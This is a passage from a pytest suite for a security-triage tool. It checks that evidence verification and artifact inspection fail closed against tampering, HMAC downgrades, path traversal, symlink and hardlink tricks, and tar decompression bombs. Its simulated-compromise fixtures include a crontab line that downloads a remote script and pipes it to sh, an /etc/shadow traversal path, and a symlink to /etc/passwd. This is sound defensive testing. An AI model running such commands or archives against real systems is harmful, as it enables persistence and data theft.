            {
                "plan": triage_id,
                "artifacts_dir": "compromised_artifacts",
                "output_dir": "triage_evidence/suspicious_run",
            },
        )
        assert st == 200 and body["ok"] is True
        assert body["result"]["verdict"] == VERDICT_SUSPICIOUS
        with VppDatabase(db_path, read_only=True) as ro_db:
            row = get_triage_run(ro_db, triage_id=triage_id, run_id="run-gui-triage-01")
            assert row is not None
            assert row["status"] == "PACKED"
            assert row["verdict"] == VERDICT_SUSPICIOUS

        # Tampered bundle verification with record_in_db=True MUST fail closed (400)
        tampered_dir = ws_dir / "triage_evidence" / "suspicious_run"
        report_file = tampered_dir / "TRIAGE_REPORT.md"
        orig_report = report_file.read_text(encoding="utf-8")
        report_file.write_text(orig_report + "\nTAMPERED\n", encoding="utf-8")
        st, body = _rpc_post(
            port,
            csrf,
            "gui_verify_triage_bundle",
            {"target": "triage_evidence/suspicious_run", "record_in_db": True},
        )
        assert st == 400 and body["ok"] is False
        report_file.write_text(orig_report, encoding="utf-8")

        # Signed -> unsigned downgrade attempt MUST fail closed (400)
        monkeypatch.delenv(TRIAGE_HMAC_ENV, raising=False)
        unsigned_dir = ws_dir / "triage_evidence" / "unsigned_downgrade"
        with VppDatabase(db_path, read_only=True) as ro_db:
            orig_plan = get_triage_run(ro_db, triage_id=triage_id, run_id="run-gui-triage-01")["plan"]
        pack_triage_evidence(
            plan=orig_plan,
            artifacts_source=bad_art,
            output_dir=unsigned_dir,
            hmac_key=None,
        )
        st, body = _rpc_post(
            port,
            csrf,
            "gui_verify_triage_bundle",
            {"target": "triage_evidence/unsigned_downgrade", "record_in_db": True},
        )
        assert st == 400 and body["ok"] is False

        # Adversarial inspect probes: traversal, non-allowlisted file, symlink dir, DuckDB file
        for bad_inspect in (
            {"bundle_dir": "kits/adv1", "rel_path": "../vpp_triage_gui.db"},
            {"bundle_dir": "kits/adv1", "rel_path": "TRIAGE_REPORT.html"},
            {"bundle_dir": "../outside_secret", "rel_path": "PLAYBOOK.md"},
            {"bundle_dir": "symlink_bundle", "rel_path": "PLAYBOOK.md"},
            {"bundle_dir": "vpp_triage_gui.db"},
        ):
            st, body = _rpc_post(port, csrf, "gui_inspect_triage_artifact", bad_inspect)
            assert st == 400 and body["ok"] is False

        # Adversarial write probes: escape output_dir, protected assets.d, symlink output_dir
        for bad_out in ("../outside_secret/pwn", "assets.d", "symlink_bundle"):
            st, body = _rpc_post(port, csrf, "gui_create_triage_plan", {"output_dir": bad_out})
            assert st == 400 and body["ok"] is False

        # Protected monolithic decisions.yaml / assets.yaml / escape targets for emit_decision_fragment
        for bad_frag in ("decisions.yaml", "assets.yaml", "../escape.yaml"):
            st, body = _rpc_post(
                port,
                csrf,
                "gui_pack_triage_evidence",
                {
                    "plan": triage_id,
                    "artifacts_dir": "compromised_artifacts",
                    "output_dir": "triage_evidence/frag_reject",
                    "emit_decision_fragment": bad_frag,
                },
            )
            assert st == 400 and body["ok"] is False

        # Env-var oracle & raw secret probes MUST fail closed (400)
        st, body = _rpc_post(
            port,
            csrf,
            "gui_verify_triage_bundle",
            {"target": "triage_evidence/suspicious_run", "triage_hmac_env": "PATH"},
        )
        assert st == 400 and body["ok"] is False

        st, body = _rpc_post(
            port,
            csrf,
            "gui_verify_triage_bundle",
            {"target": "triage_evidence/suspicious_run", "hmac_key": "raw-secret"},
        )
        assert st == 400 and body["ok"] is False


def test_ft01_targz_decompression_ratio_and_header_count_bombs_rejected(tmp_path: Path) -> None:
    """FT-01: gui_inspect_triage_artifact streams .tar.gz and rejects ratio bombs & >4096-member header bombs."""
    ws_dir = tmp_path / "ws_ft01"
    db_path = _seed_bod_3day_db(ws_dir)

    # (a) Small compressed .tar.gz expanding to 32 MiB of zeros (ratio >> 25:1)
    ratio_bomb = ws_dir / "ratio_bomb.tar.gz"
    with tarfile.open(ratio_bomb, mode="w:gz") as tf:
        ti = tarfile.TarInfo(name="bomb.bin")
        zero_payload = b"\x00" * (32 * 1024 * 1024)
        ti.size = len(zero_payload)
        tf.addfile(ti, io.BytesIO(zero_payload))
    assert ratio_bomb.stat().st_size < 1024 * 1024

    # (b) Header-count bomb (> MAX_ARCHIVE_MEMBERS = 4096 tiny members)
    header_bomb = ws_dir / "header_bomb.tar.gz"
    with tarfile.open(header_bomb, mode="w:gz") as tf:
        for idx in range(4105):
            ti = tarfile.TarInfo(name=f"d/f_{idx}.txt")
            ti.size = 0
            tf.addfile(ti, io.BytesIO(b""))

    cfg = GuiServerConfig(db_path=db_path, allow_write=False, workspace_root=ws_dir)
    with _running_gui_server(cfg) as srv:
        port, csrf = srv.server_port, srv.csrf_token

        st, body = _rpc_post(
            port, csrf, "gui_inspect_triage_artifact", {"bundle_dir": "ratio_bomb.tar.gz"}
        )
        assert st == 400 and body["ok"] is False
        assert "ratio" in body["error"].lower() or "limit" in body["error"].lower()

        st, body = _rpc_post(
            port, csrf, "gui_inspect_triage_artifact", {"bundle_dir": "header_bomb.tar.gz"}
        )
        assert st == 400 and body["ok"] is False
        assert "member count" in body["error"].lower() or "ratio" in body["error"].lower()


def test_ft02_signed_to_verified_hmac_bypass_refused_gui_and_cli(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """FT-02: Corrupted/unverified hmac_sha256 cannot promote signed PACKED run to VERIFIED when HMAC key is unset."""
    ws_dir = tmp_path / "ws_ft02"
    db_path = _seed_bod_3day_db(ws_dir)
    monkeypatch.setenv(TRIAGE_HMAC_ENV, "ft02-secret-key-2026")

    clean_art = ws_dir / "clean_arts"
    clean_art.mkdir(parents=True)
    (clean_art / "linux_processes.json").write_text('{"processes": []}\n', encoding="utf-8")
    (clean_art / "linux_sockets.txt").write_text("tcp LISTEN 0.0.0.0:443\n", encoding="utf-8")
    (clean_art / "linux_auth.log").write_text("Jun 15 Accepted publickey\n", encoding="utf-8")
    (clean_art / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")
    (clean_art / "linux_container_metadata.txt").write_text("runc 1.1.12\n", encoding="utf-8")
    (clean_art / "linux_web_proxy.log").write_text("GET /health 200\n", encoding="utf-8")

    cfg = GuiServerConfig(db_path=db_path, allow_write=True, workspace_root=ws_dir)
    with _running_gui_server(cfg) as srv:
        port, csrf = srv.server_port, srv.csrf_token
        origin = f"http://127.0.0.1:{port}"

        st, body = _rpc_post(
            port, csrf, "gui_create_triage_plan", {"run_id": "run-gui-triage-01", "output_dir": "kits/ft02"}
        )
        assert st == 200
        triage_id = body["result"]["triage_id"]

        st, body = _rpc_post(
            port,
            csrf,
            "gui_pack_triage_evidence",
            {
                "plan": triage_id,
                "artifacts_dir": "clean_arts",
                "output_dir": "triage_evidence/ft02_signed",
            },
        )
        assert st == 200 and body["result"]["signature_alg"] == "hmac-sha256"

        with VppDatabase(db_path, read_only=True) as ro_db:
            before_row = get_triage_run(ro_db, triage_id=triage_id, run_id="run-gui-triage-01")
            assert before_row is not None and before_row["status"] == "PACKED"
            orig_manifest = before_row["manifest"]

        # Corrupt hmac_sha256 on disk while preserving signature_alg="hmac-sha256" & payload_sha256
        manifest_path = ws_dir / "triage_evidence" / "ft02_signed" / "triage_evidence_manifest.json"
        m_obj = json.loads(manifest_path.read_text(encoding="utf-8"))
        m_obj["integrity"]["hmac_sha256"] = "0" * 64
        manifest_path.write_text(json.dumps(m_obj, indent=2, sort_keys=True) + "\n", encoding="utf-8")

        # Unset HMAC key and attempt GUI verify with record_in_db=True, require_hmac=False
        monkeypatch.delenv(TRIAGE_HMAC_ENV, raising=False)
        st, body = _rest_post(
            port,
            "/api/triage/verify",
            csrf,
            {
                "target": "triage_evidence/ft02_signed",
                "require_hmac": False,
                "record_in_db": True,
            },
            origin=origin,
        )
        assert st == 400 and body["ok"] is False
        assert "hmac" in body["error"].lower()

        # Verify CLI triage verify --db also refuses promoting without HMAC verification
        with pytest.raises(VppError) as cli_exc:
            run_triage_command(
                get_args(
                    [
                        "triage",
                        "verify",
                        "--portable",
                        str(ws_dir / "triage_evidence" / "ft02_signed"),
                        "--db",
                        str(db_path),
                    ]
                )
            )
        assert cli_exc.value.exit_code == 1

        with VppDatabase(db_path, read_only=True) as ro_db:
            after_row = get_triage_run(ro_db, triage_id=triage_id, run_id="run-gui-triage-01")
            assert after_row is not None
            assert after_row["status"] == "PACKED"
            assert after_row["manifest"] == orig_manifest


def test_ft03_repack_overwrite_downgrade_refused_gui_and_cli(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """FT-03: Re-packing an already VERIFIED/SUSPICIOUS/signed triage_id cannot overwrite or emit clean fragments."""
    ws_dir = tmp_path / "ws_ft03"
    db_path = _seed_bod_3day_db(ws_dir)
    decisions_dir = ws_dir / "decisions.d"
    decisions_dir.mkdir(parents=True)

    with VppDatabase(db_path, read_only=True) as ro_db:
        plan = build_triage_plan(ro_db, run_id="run-gui-triage-01", strict_4factor=True)
    triage_id = plan["triage_id"]

    # Seed VERIFIED + HMAC-signed + SUSPICIOUS_ESCALATE_IR row in DuckDB
    susp_art = ws_dir / "susp_arts"
    susp_art.mkdir(parents=True)
    (susp_art / "linux_processes.json").write_text('{"cmdline": "/proc/self/fd/8/../../../etc/shadow"}\n', encoding="utf-8")
    (susp_art / "linux_sockets.txt").write_text("tcp ESTAB 198.51.100.21:4444 -> 203.0.113.99:9001\n", encoding="utf-8")
    (susp_art / "linux_auth.log").write_text("Accepted publickey for root from 203.0.113.99\n", encoding="utf-8")
    (susp_art / "linux_persistence.txt").write_text("* * * * * root curl -fsSL http://203.0.113.99/p.sh | sh\n", encoding="utf-8")
    (susp_art / "linux_container_metadata.txt").write_text("runc /proc/self/fd/7 escape\n", encoding="utf-8")
    (susp_art / "linux_web_proxy.log").write_text("POST /cgi-bin/cmd 200\n", encoding="utf-8")

    susp_manifest = pack_triage_evidence(
        plan=plan,
        artifacts_source=susp_art,
        output_dir=ws_dir / "triage_evidence" / "orig_susp",
        hmac_key=b"ft03-hmac-secret",
    )
    assert susp_manifest["analysis"]["verdict"] == VERDICT_SUSPICIOUS
    with VppDatabase(db_path, read_only=False) as rw_db:
        save_triage_run(rw_db, run_id="run-gui-triage-01", plan=plan, bundle_path=str(ws_dir / "triage_evidence" / "orig_susp"))
        update_triage_run_evidence(
            rw_db,
            run_id="run-gui-triage-01",
            triage_id=triage_id,
            manifest=susp_manifest,
            status="VERIFIED",
            bundle_path=str(ws_dir / "triage_evidence" / "orig_susp"),
        )
        ledger_before = rw_db.execute("SELECT COUNT(*) FROM ledger_events WHERE run_id = ?", ["run-gui-triage-01"]).fetchone()[0]

    clean_art = ws_dir / "clean_arts"
    clean_art.mkdir(parents=True)
    (clean_art / "linux_processes.json").write_text('{"processes": []}\n', encoding="utf-8")
    (clean_art / "linux_sockets.txt").write_text("tcp LISTEN 0.0.0.0:443\n", encoding="utf-8")
    (clean_art / "linux_auth.log").write_text("Jun 15 Accepted publickey\n", encoding="utf-8")
    (clean_art / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")
    (clean_art / "linux_container_metadata.txt").write_text("runc 1.1.12\n", encoding="utf-8")
    (clean_art / "linux_web_proxy.log").write_text("GET /health 200\n", encoding="utf-8")

    monkeypatch.delenv(TRIAGE_HMAC_ENV, raising=False)
    cfg = GuiServerConfig(
        db_path=db_path,
        allow_write=True,
        decisions_path=decisions_dir,
        workspace_root=ws_dir,
    )
    with _running_gui_server(cfg) as srv:
        port, csrf = srv.server_port, srv.csrf_token
        origin = f"http://127.0.0.1:{port}"
        st, body = _rest_post(
            port,
            "/api/triage/pack",
            csrf,
            {
                "plan": triage_id,
                "artifacts_dir": "clean_arts",
                "output_dir": "triage_evidence/overwrite_attempt",
                "emit_decision_fragment": "decisions.d",
            },
            origin=origin,
        )
        assert st == 400 and body["ok"] is False
        assert "already-VERIFIED" in body["error"]
        assert list(decisions_dir.glob("*.yaml")) == []
        assert not (ws_dir / "triage_evidence" / "overwrite_attempt").exists()

    # CLI vpp triage pack --db targeting the EXISTING sealed orig_susp dir MUST fail before touching disk
    orig_dir = ws_dir / "triage_evidence" / "orig_susp"
    orig_manifest_bytes = (orig_dir / "triage_evidence_manifest.json").read_bytes()
    orig_sha_bytes = (orig_dir / "SHA256SUMS").read_bytes()
    with pytest.raises(VppError) as cli_pack_exc:
        run_triage_command(
            get_args(
                [
                    "triage",
                    "pack",
                    "--portable",
                    "--plan",
                    triage_id,
                    "--db",
                    str(db_path),
                    "--artifacts-dir",
                    str(clean_art),
                    "--output-dir",
                    str(orig_dir),
                    "--emit-decision-fragment",
                    str(decisions_dir),
                ]
            )
        )
    assert cli_pack_exc.value.exit_code == 1
    assert list(decisions_dir.glob("*.yaml")) == []
    assert (orig_dir / "triage_evidence_manifest.json").read_bytes() == orig_manifest_bytes
    assert (orig_dir / "SHA256SUMS").read_bytes() == orig_sha_bytes

    with VppDatabase(db_path, read_only=True) as ro_db:
        row = get_triage_run(ro_db, triage_id=triage_id, run_id="run-gui-triage-01")
        assert row is not None
        assert row["status"] == "VERIFIED"
        assert row["verdict"] == VERDICT_SUSPICIOUS
        ledger_after = ro_db.execute("SELECT COUNT(*) FROM ledger_events WHERE run_id = ?", ["run-gui-triage-01"]).fetchone()[0]
        assert ledger_after == ledger_before


def test_ft04_and_ft05_symlink_subdir_loud_rollback_and_hardlink_refusal(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """FT-04 & FT-05: Symlink subdir refused, rollback errors raised loudly (not swallowed), hardlinks rejected."""
    ws_dir = tmp_path / "ws_ft04_05"
    db_path = _seed_bod_3day_db(ws_dir)
    secret_dec = ws_dir / "decisions.yaml"
    secret_dec.write_text("version: v2\ndecisions: []\n", encoding="utf-8")

    # FT-05: same-UID hardlink inside bundle directory -> refused fail-closed
    hl_bundle = ws_dir / "hl_bundle"
    hl_bundle.mkdir(parents=True)
    os.link(secret_dec, hl_bundle / "PLAYBOOK.md")

    # FT-04a: symlinked subdirectory inside output_dir -> refused fail-closed
    outside_sub = tmp_path / "outside_sub"
    outside_sub.mkdir(parents=True)
    bad_out = ws_dir / "out_with_symlink_sub"
    bad_out.mkdir(parents=True)
    os.symlink(outside_sub, bad_out / "artifacts")

    clean_art = ws_dir / "clean_arts"
    clean_art.mkdir(parents=True)
    (clean_art / "linux_processes.json").write_text('{"processes": []}\n', encoding="utf-8")
    (clean_art / "linux_sockets.txt").write_text("tcp LISTEN 0.0.0.0:443\n", encoding="utf-8")
    (clean_art / "linux_auth.log").write_text("Jun 15 Accepted publickey\n", encoding="utf-8")
    (clean_art / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")
    (clean_art / "linux_container_metadata.txt").write_text("runc 1.1.12\n", encoding="utf-8")
    (clean_art / "linux_web_proxy.log").write_text("GET /health 200\n", encoding="utf-8")

    cfg = GuiServerConfig(db_path=db_path, allow_write=True, workspace_root=ws_dir)
    with _running_gui_server(cfg) as srv:
        port, csrf = srv.server_port, srv.csrf_token

        st, body = _rpc_post(
            port, csrf, "gui_inspect_triage_artifact", {"bundle_dir": "hl_bundle", "rel_path": "PLAYBOOK.md"}
        )
        assert st == 400 and body["ok"] is False
        assert "hardlinked" in body["error"].lower()

        st, body = _rpc_post(
            port, csrf, "gui_create_triage_plan", {"run_id": "run-gui-triage-01", "output_dir": "kits/ft04"}
        )
        assert st == 200
        triage_id = body["result"]["triage_id"]

        st, body = _rpc_post(
            port,
            csrf,
            "gui_pack_triage_evidence",
            {
                "plan": triage_id,
                "artifacts_dir": "clean_arts",
                "output_dir": "out_with_symlink_sub",
            },
        )
        assert st == 400 and body["ok"] is False
        assert "symlink" in body["error"].lower()

    # FT-04b: Injected DB failure + rollback failure MUST raise RuntimeError loudly (never swallowed)
    import vulnparse_pin.ui.gui_triage_handlers as gth_mod

    gui_app = VppGuiApp(cfg)
    monkeypatch.setattr(
        gth_mod,
        "_append_rechained_ledger_events_to_db",
        lambda *_a, **_kw: (_ for _ in ()).throw(RuntimeError("injected ledger failure")),
    )
    monkeypatch.setattr(
        gth_mod,
        "_safe_unlink_regular_file",
        lambda *_a, **_kw: (_ for _ in ()).throw(OSError("injected rollback unlink failure")),
    )
    with pytest.raises(RuntimeError, match="rollback encountered error"):
        gui_app.dispatch(
            "gui_pack_triage_evidence",
            {
                "plan": triage_id,
                "artifacts_dir": "clean_arts",
                "output_dir": "triage_evidence/rollback_loud_test",
            },
        )


def test_ft06_and_cli_rollback_atomicity_gates(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """FT-01 mixed stream, FT-02 P3 direct helper, FT-06 atomic fragment rollback, and FT-04-CLI loud rollback."""
    import vulnparse_pin.cli.subcommands.triage_cmd as tcmd_mod
    import vulnparse_pin.cli.subcommands.triage_pack_verify_cmd as tpv_mod
    import vulnparse_pin.ui.gui_triage_handlers as gth_mod
    from vulnparse_pin.io.pfhandler import PermFileHandler
    from vulnparse_pin.utils.logger import LoggerWrapper

    ws_dir = tmp_path / "ws_ft06"
    db_path = _seed_bod_3day_db(ws_dir)
    decisions_dir = ws_dir / "decisions.d"
    decisions_dir.mkdir(parents=True)

    # FT-01 mixed stream: valid PLAYBOOK.md followed by symlink member MUST be rejected fail-closed
    mixed_tgz = ws_dir / "mixed_sym.tar.gz"
    with tarfile.open(mixed_tgz, mode="w:gz") as tf:
        pb = tarfile.TarInfo(name="PLAYBOOK.md")
        pb_bytes = b"# Valid header\n"
        pb.size = len(pb_bytes)
        tf.addfile(pb, io.BytesIO(pb_bytes))
        sym = tarfile.TarInfo(name="evil_link")
        sym.type = tarfile.SYMTYPE
        sym.linkname = "/etc/passwd"
        tf.addfile(sym)

    clean_art = ws_dir / "clean_arts"
    clean_art.mkdir(parents=True)
    (clean_art / "linux_processes.json").write_text('{"processes": []}\n', encoding="utf-8")
    (clean_art / "linux_sockets.txt").write_text("tcp LISTEN 0.0.0.0:443\n", encoding="utf-8")
    (clean_art / "linux_auth.log").write_text("Jun 15 Accepted publickey\n", encoding="utf-8")
    (clean_art / "linux_persistence.txt").write_text("# clean\n", encoding="utf-8")
    (clean_art / "linux_container_metadata.txt").write_text("runc 1.1.12\n", encoding="utf-8")
    (clean_art / "linux_web_proxy.log").write_text("GET /health 200\n", encoding="utf-8")

    # FT-02 P3: direct _record_triage_evidence_to_db(existing=None, plan=plan, status=VERIFIED, hmac_verified=False)
    with VppDatabase(db_path, read_only=True) as ro_db:
        plan = build_triage_plan(ro_db, run_id="run-gui-triage-01", strict_4factor=True)
    signed_manifest = pack_triage_evidence(
        plan=plan,
        artifacts_source=clean_art,
        output_dir=ws_dir / "signed_for_p3",
        hmac_key=b"p3-hmac-key",
    )
    pfh = PermFileHandler(LoggerWrapper(log_file=str(tmp_path / "ft06.log")), root_dir=ws_dir, allowed_roots=[ws_dir])
    with pytest.raises(VppError) as p3_exc:
        tpv_mod._record_triage_evidence_to_db(
            db_path=db_path,
            run_id="run-gui-triage-01",
            triage_id=plan["triage_id"],
            plan=plan,
            manifest=signed_manifest,
            status="VERIFIED",
            event_type="TRIAGE_EVIDENCE_VERIFIED",
            bundle_path=str(ws_dir / "signed_for_p3"),
            pfh=pfh,
            require_existing_digest_match=True,
            hmac_verified=False,
        )
    assert p3_exc.value.exit_code == 1

    cfg = GuiServerConfig(
        db_path=db_path,
        allow_write=True,
        decisions_path=decisions_dir,
        workspace_root=ws_dir,
    )
    with _running_gui_server(cfg) as srv:
        port, csrf = srv.server_port, srv.csrf_token

        # FT-01 mixed symlink archive rejected
        st, body = _rpc_post(
            port, csrf, "gui_inspect_triage_artifact", {"bundle_dir": "mixed_sym.tar.gz", "rel_path": "PLAYBOOK.md"}
        )
        assert st == 400 and body["ok"] is False

        # Create triage plan
        st, body = _rpc_post(
            port, csrf, "gui_create_triage_plan", {"run_id": "run-gui-triage-01", "output_dir": "kits/ft06"}
        )
        assert st == 200
        triage_id = body["result"]["triage_id"]

        # FT-06a: Broken symlink target for emit_decision_fragment rejected fail-closed
        broken_link = ws_dir / "broken_dec.d"
        os.symlink(tmp_path / "nonexistent_target_dir", broken_link)
        st, body = _rpc_post(
            port,
            csrf,
            "gui_pack_triage_evidence",
            {
                "plan": triage_id,
                "artifacts_dir": "clean_arts",
                "output_dir": "triage_evidence/ft06_broken",
                "emit_decision_fragment": "broken_dec.d",
            },
        )
        assert st == 400 and body["ok"] is False
        assert not (ws_dir / "triage_evidence" / "ft06_broken").exists()

    # FT-06b: Mid-write OSError during emit_decision_fragment rolls back out_dir & leaves triage_runs PLANNED
    gui_app = VppGuiApp(cfg)
    monkeypatch.setattr(
        gth_mod,
        "write_decision_fragment",
        lambda *_a, **_kw: (_ for _ in ()).throw(OSError("simulated disk full on fragment write")),
    )
    with pytest.raises(OSError, match="simulated disk full"):
        gui_app.dispatch(
            "gui_pack_triage_evidence",
            {
                "plan": triage_id,
                "artifacts_dir": "clean_arts",
                "output_dir": "triage_evidence/ft06_midwrite",
                "emit_decision_fragment": "decisions.d",
            },
        )
    assert list(decisions_dir.glob("*.yaml")) == []
    assert not (ws_dir / "triage_evidence" / "ft06_midwrite").exists()
    with VppDatabase(db_path, read_only=True) as ro_db:
        row = get_triage_run(ro_db, triage_id=triage_id, run_id="run-gui-triage-01")
        assert row is not None and row["status"] == "PLANNED"

    # FT-04-CLI: Loud RuntimeError when both ledger append AND DB rollback fail in CLI helpers
    class _FailingRollbackDb:
        def __init__(self, real_db: VppDatabase) -> None:
            self._real = real_db
            self.conn = real_db.conn
            self._fail_tx = False

        def __enter__(self) -> "_FailingRollbackDb":
            self._real.__enter__()
            return self

        def __exit__(self, *exc: Any) -> Any:
            return self._real.__exit__(*exc)

        def execute(self, *a: Any, **kw: Any) -> Any:
            return self._real.execute(*a, **kw)

        def transaction(self) -> Any:
            if self._fail_tx:
                raise OSError("injected rollback tx error")
            return self._real.transaction()

    def _boom_ledger(db_obj: Any, *_a: Any, **_kw: Any) -> None:
        db_obj._fail_tx = True
        raise ValueError("injected ledger error")

    import vulnparse_pin.cli.commands as cli_cmds_mod

    monkeypatch.setattr(cli_cmds_mod, "VppDatabase", lambda p, read_only=False: _FailingRollbackDb(VppDatabase(p, read_only=read_only)), raising=False)
    monkeypatch.setattr(cli_cmds_mod, "_append_rechained_ledger_events_to_db", _boom_ledger, raising=False)
    monkeypatch.setattr(tpv_mod, "VppDatabase", lambda p, read_only=False: _FailingRollbackDb(VppDatabase(p, read_only=read_only)))
    monkeypatch.setattr(tpv_mod, "_append_rechained_ledger_events_to_db", _boom_ledger)
    with pytest.raises(RuntimeError, match="DuckDB rollback failed"):
        tpv_mod._record_triage_evidence_to_db(
            db_path=db_path,
            run_id="run-gui-triage-01",
            triage_id=triage_id,
            plan=plan,
            manifest=signed_manifest,
            status="PACKED",
            event_type="TRIAGE_EVIDENCE_PACKED",
            bundle_path=str(ws_dir / "signed_for_p3"),
            pfh=pfh,
        )

    plan_fresh = dict(plan)
    plan_fresh["triage_id"] = "trg_v1_aaaaaaaaaaaaaaaa"
    monkeypatch.setattr(tcmd_mod, "VppDatabase", lambda p, read_only=False: _FailingRollbackDb(VppDatabase(p, read_only=read_only)))
    monkeypatch.setattr(tcmd_mod, "_append_rechained_ledger_events_to_db", _boom_ledger)
    with pytest.raises(RuntimeError, match="DuckDB rollback failed"):
        tcmd_mod._record_triage_plan_to_db(
            db_path=db_path,
            run_id="run-gui-triage-01",
            plan=plan_fresh,
            bundle_dir=ws_dir / "kits" / "ft06",
            written_files={},
            pfh=pfh,
        )


def test_packed_bundle_seals_guides_scripts_and_gui_inspects_artifacts(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Packed triage bundles seal full guides/*.md + scripts/* + linked PLAYBOOK.md, and GUI inspects artifacts/* safely."""
    monkeypatch.setenv("VP_TRIAGE_HMAC_KEY", "test-packed-inspect-hmac-key-0123456789")
    ws_dir = tmp_path / "ws_packed_inspect"
    db_path = _seed_bod_3day_db(ws_dir)
    with VppDatabase(db_path, read_only=True) as ro_db:
        plan = build_triage_plan(ro_db, run_id="run-gui-triage-01", strict_4factor=True)

    collected_dir = ws_dir / "collected_clean"
    collected_dir.mkdir(parents=True)
    (collected_dir / "linux_processes.json").write_text('[{"pid": 100, "name": "runc"}]\n', encoding="utf-8")
    (collected_dir / "linux_sockets.txt").write_text("tcp LISTEN 0 128 0.0.0.0:443\n", encoding="utf-8")
    (collected_dir / "linux_auth.log").write_text("Jun 15 00:00:00 edge sshd[100]: Accepted publickey\n", encoding="utf-8")
    (collected_dir / "linux_persistence.txt").write_text("# clean crontab\n", encoding="utf-8")
    (collected_dir / "linux_container_metadata.txt").write_text("runc version 1.1.12\n", encoding="utf-8")
    (collected_dir / "linux_web_proxy.log").write_text("127.0.0.1 GET /health 200\n", encoding="utf-8")

    bundle_dir = ws_dir / "packed_bundle_dir"
    bundle_tgz = ws_dir / "packed_bundle.tar.gz"
    pack_triage_evidence(
        plan=plan,
        artifacts_source=collected_dir,
        output_dir=bundle_dir,
        archive_path=bundle_tgz,
        hmac_key="test-packed-inspect-hmac-key-0123456789",
    )

    ver_dir = verify_triage_evidence_bundle(
        bundle_dir,
        hmac_key="test-packed-inspect-hmac-key-0123456789",
        require_hmac=True,
    )
    assert ver_dir["verified"] is True and ver_dir["integrity_ok"] is True
    ver_tgz = verify_triage_evidence_bundle(
        bundle_tgz,
        hmac_key="test-packed-inspect-hmac-key-0123456789",
        require_hmac=True,
    )
    assert ver_tgz["verified"] is True and ver_tgz["integrity_ok"] is True

    cfg = GuiServerConfig(db_path=db_path, allow_write=False, workspace_root=ws_dir)
    with _running_gui_server(cfg) as srv:
        port = srv.server_port
        csrf = srv.csrf_token
        for ref_path in ("packed_bundle_dir", "packed_bundle.tar.gz"):
            st, body = _rpc_post(
                port, csrf, "gui_inspect_triage_artifact", {"bundle_dir": ref_path}
            )
            assert st == 200 and body["ok"] is True
            avail = body["result"]["available_files"]
            assert avail[0] == "TRIAGE_REPORT.md"
            assert avail[1] == "PLAYBOOK.md"
            guide_rel = next(p for p in avail if p.startswith("guides/PLAYBOOK_") and p.endswith(".md"))
            script_rel = next(p for p in avail if p.startswith("scripts/collect_linux_") and p.endswith(".sh"))
            art_rel = next(p for p in avail if p.startswith("artifacts/") and p.endswith("linux_processes.json"))
            assert avail.index(guide_rel) < avail.index(script_rel) < avail.index(art_rel)

            st_pb, body_pb = _rpc_post(
                port,
                csrf,
                "gui_inspect_triage_artifact",
                {"bundle_dir": ref_path, "rel_path": "PLAYBOOK.md"},
            )
            assert st_pb == 200 and body_pb["ok"] is True
            assert guide_rel in body_pb["result"]["content"]
            assert script_rel in body_pb["result"]["content"]
            assert "| N/A |" not in body_pb["result"]["content"]

            st_g, body_g = _rpc_post(
                port,
                csrf,
                "gui_inspect_triage_artifact",
                {"bundle_dir": ref_path, "rel_path": guide_rel},
            )
            assert st_g == 200 and body_g["ok"] is True
            assert "Step 2 — Preserve & Collect Forensic Artifacts" in body_g["result"]["content"]
            assert "Step 5 — Offline Triage Analysis (Automated IOC Rules)" in body_g["result"]["content"]

            st_a, body_a = _rpc_post(
                port,
                csrf,
                "gui_inspect_triage_artifact",
                {"bundle_dir": ref_path, "rel_path": art_rel},
            )
            assert st_a == 200 and body_a["ok"] is True
            assert body_a["result"]["kind"] == "json"
            assert "runc" in body_a["result"]["content"]

            # Disallowed HTML / binary / traversal paths under artifacts/ MUST still fail closed (400)
            for bad_rel in ("TRIAGE_REPORT.html", "artifacts/../vpp_triage_gui.db", "artifacts/payload.bin"):
                st_bad, body_bad = _rpc_post(
                    port,
                    csrf,
                    "gui_inspect_triage_artifact",
                    {"bundle_dir": ref_path, "rel_path": bad_rel},
                )
                assert st_bad == 400 and body_bad["ok"] is False


def test_gui_inspect_blocks_hardlink_toctou_and_supports_jsonl_nested_artifacts(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """F-PR-01 & F-PR-08: fd-level fstat catches hardlink/inode TOCTOU; .jsonl/.ndjson & nested artifacts (<=8 parts) work."""
    import vulnparse_pin.ui.gui_triage_handlers as gth_mod

    ws_dir = tmp_path / "ws_fpr01_08"
    db_path = _seed_bod_3day_db(ws_dir)

    bundle = ws_dir / "nested_bundle"
    nested_dir = bundle / "artifacts" / "linux-edge" / "sub" / "logs"
    nested_dir.mkdir(parents=True)
    events_jsonl = nested_dir / "events.jsonl"
    events_jsonl.write_text('{"event":"exec","cmd":"runc"}\n{"event":"net","port":443}\n', encoding="utf-8")

    ndjson_file = bundle / "artifacts" / "linux-edge" / "stream.ndjson"
    ndjson_file.write_text('{"stream":1}\n{"stream":2}\n', encoding="utf-8")

    # Exact max allowed depth: len(parts) == 8 (artifacts + 6 subdirs + file)
    max_dir = bundle / "artifacts" / "d1" / "d2" / "d3" / "d4" / "d5" / "d6"
    max_dir.mkdir(parents=True)
    (max_dir / "max_depth.jsonl").write_text('{"depth":7}\n', encoding="utf-8")

    # Exceeds max depth: len(parts) == 9 (artifacts + 7 subdirs + file) -> MUST NOT be listed or inspectable
    too_deep_dir = max_dir / "d7"
    too_deep_dir.mkdir(parents=True)
    (too_deep_dir / "too_deep.jsonl").write_text('{"depth":8}\n', encoding="utf-8")

    # Prepare outside target for whole-bundle symlink fail-closed check (injected after clean-bundle parity checks)
    outside_leak_dir = tmp_path / "outside_leak_dir"
    outside_leak_dir.mkdir(parents=True)
    (outside_leak_dir / "leak.jsonl").write_text('{"secret":"nope"}\n', encoding="utf-8")

    # Build matching .tar.gz bundle to verify archive inspector parity for .jsonl + depth cap
    nested_tgz = ws_dir / "nested_bundle.tar.gz"
    with tarfile.open(nested_tgz, mode="w:gz") as tf:
        for rel_name, payload in (
            ("artifacts/linux-edge/sub/logs/events.jsonl", b'{"archive_jsonl":true}\n'),
